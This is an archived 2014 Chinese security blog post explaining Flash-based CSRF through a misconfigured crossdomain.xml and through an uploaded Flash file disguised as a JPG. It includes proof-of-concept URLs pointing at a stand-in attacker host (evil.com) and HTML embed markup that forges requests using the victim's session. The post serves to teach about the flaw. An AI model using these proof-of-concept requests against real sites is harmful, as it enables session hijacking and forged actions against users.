---
title: 也来聊聊 Flash CSRF
author: Chu
blog_name: Chu's BLoG
blog_url: https://sh3ll.me/
source_url: https://sh3ll.me/posts/something-about-flash-csrf
published_at: '2014-05-28'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- Chu
- 网络安全
- 编程开发
summary: Chu 的博客
license: 版权归原作者所有
content_hash: sha256:015455faaa7741bae65c05377967642cdbaec509cb738ebadc8b0960b9826253
---

> **原文标题**：也来聊聊 Flash CSRF
> **作者 / 博客**：Chu（[Chu's BLoG](https://sh3ll.me/)）
> **原文链接**：<https://sh3ll.me/posts/something-about-flash-csrf>
> **发布日期**：2014-05-28 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

发布时间: 2014-05-28 21:19
更新时间: 2014-06-04 21:19

update 2014/06/04

这篇文章里面的技巧非常 Nice~

<http://blog.detectify.com/post/86298380233/the-pitfalls-of-allowing-file-uploads-on-your-website>

---

看到 ping0s 在 FB 上放出了关于 Flash CSRF 的一些东西，也来聊一聊，just share.

Flash CSRF 通常是由于 crossdomain.xml 配置不当造成的，利用方法是使用 swf 文件跨域发起请求。当 crossdomain.xml 配置得当时，我们也可以从目标站点发起伪造请求。

## crossdomain.xml 配置不当时直接请求

```xml
<?xml version="1.0"?>
<cross-domain-policy>
    <allow-access-from domain="*" />
</cross-domain-policy>
```

上面的 crossdomain.xml 文件配置允任何域的 Flash 对本域发起 HTTP 请求，危害非常大。

hi.php:

```php
<?php
    if ($_COOKIE['user']=='admin') {
        echo "hi, admin.";
    }
    else {
        echo "you need to login.";
    }
?>
```

POC：http://evil.com/xss.swf?a=get&c=http://localhost/hi.php Firebug 下可以看到，我们成功继承浏览器会话，请求了 localhost 域的 hi.php

![](./images/01.webp)

## crossdomain.xml 配置正确，从本域 Flash 发起请求

重新配置crossdomain.xml，限制允许 localhost 域的 Flash 请求。

```xml
<?xml version="1.0"?>
<cross-domain-policy>
    <allow-access-from domain="localhost" />
</cross-domain-policy>
```

这时我们可以向目标站点上传 Flash 文件，通过 HTML 中的 object 和 embed 标签引用上传的 Flash 发起请求(注意，我们上传的文件不一定是 swf 后缀，和 script 标签类似，不一定要求是 js 后缀。)。POC:

```html
<html>
<head>
    <title>FlashCSRF POC</title>
</head>
<body>
    <object classid="clsid:d27cdb6e-ae6d-11cf-96b8-444553540000" codebase="http://fpdownload.macromedia.com/pub/shockwave/cabs/flash/swflash.cab#version=7,0,0,0" width="500" height="500" id="FlashVars" align="middle"/>
        <paramname="allowScriptAccess" value="always"/>
        <paramname="movie" value="http://localhost/xss.jpg" />
        <paramname="FlashVars" value="a=get&c=http://localhost/hi.php"/>
        <paramname="quality" value="high" />
        <embed src="http://localhost/xss.jpg" quality="high" bgcolor="#ffffff" width="500" height="500" name="FlashVars" align="middle" allowScriptAccess="always" FlashVars="a=get&c=http://localhost/hi.php" type="application/x-shockwave-flash" pluginspage="http://www.macromedia.com/go/getflashplayer"/>
    </object/>
</body>
</html>
```

<http://evil.com/poc.html>

![](./images/02.webp)

这里的 object 标签内嵌 embed 标签是为了兼容大多数浏览器。通过 Flash 从本域发起的请求可以绕过一些限制，如 referer 等。

References：

- <http://www.80sec.com/csrf-with-flash.html>
- <http://dushii.blog.163.com/blog/static/173051932009413104931351/>
